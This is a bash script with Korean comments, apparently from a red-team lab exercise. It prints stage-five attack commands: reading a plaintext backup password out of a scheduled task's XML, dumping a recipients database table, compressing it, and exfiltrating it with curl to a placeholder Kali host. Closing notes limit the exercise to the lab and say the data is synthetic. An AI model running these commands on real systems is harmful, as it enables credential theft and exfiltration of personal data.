#!/bin/bash
# ============================================================
# 5단계 — DB 덤프 + 외부 유출 명령 (A5-01 ~ A5-04)
# ============================================================
# ※ 이 명령은 SKY-DC01 DA 세션에서 실행한다.
#    Kali에서는 01-exfil-receiver.py 를 먼저 기동.
# ============================================================

cat <<'COMMANDS'
# ──────────────────────────────────────────────
# SKY-DC01 DA 세션에서 실행
# ──────────────────────────────────────────────

# A5-01: svc_backup 예약작업에서 backup_admin 평문 credential 확보
schtasks /query /tn "SkyLogis_DB_Backup" /xml
# → <Credentials><Password>Backup@Sky2026!</Password> 확인
#   (비밀번호는 accounts-registry.md §3: backup_admin)

# A5-02: DB 덤프 (backup_admin → SKY-DB01:3306)
# 비밀번호: <accounts-registry.md §3: backup_admin>
mysql -h 10.20.30.20 -u backup_admin -p skylogis_db ^
  -e "SELECT * FROM shipment_recipients;" > C:\Users\Public\recipients_dump.csv

# 또는 mysqldump:
# mysqldump -h 10.20.30.20 -u backup_admin -p skylogis_db shipment_recipients > C:\Users\Public\recipients_dump.sql

# A5-03: 압축
powershell Compress-Archive -Path C:\Users\Public\recipients_dump.csv -DestinationPath C:\Users\Public\dump.zip

# A5-04: 유출 — curl HTTP POST (D-40)
# Kali 수신: python3 01-exfil-receiver.py --port 8080
curl -X POST -F "file=@C:\Users\Public\dump.zip" http://<KALI_IP>:8080/upload

# 전송 확인
echo "유출 완료. Kali 수신 서버 로그 확인."

COMMANDS

echo ""
echo "── 주의 사항 ──"
echo " - 수신 서버는 Kali만 (랩 외부 전송 금지, S-07)"
echo " - 수신 파일은 실습 종료 후 삭제"
echo " - shipment_recipients는 합성 데이터 (S-09)"
